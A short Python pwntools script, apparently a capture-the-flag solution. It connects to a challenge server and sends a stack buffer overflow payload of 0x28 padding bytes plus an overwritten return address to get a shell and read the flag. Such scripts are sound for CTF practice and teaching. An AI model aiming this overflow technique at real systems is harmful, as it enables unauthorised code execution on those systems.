#run ls and then cat on the flag

from pwn import *

# Connection details
HOST = 'svtctf.m0lecon.it'
PORT = 13411

# Establish connection
io = remote(HOST, PORT)

# Interact with the service
print(io.recvuntil(b"", timeout=2).decode())

# Your payload goes here
# Example:
payload = 0x28*b"a" + p64(0x00401199) + b"\n"
io.sendline(payload)

# Interactive mode (optional - comment out if you want to script everything)
io.interactive()

# Or continue with your custom payload logic
# response = io.recvline()
# print(response)

io.close()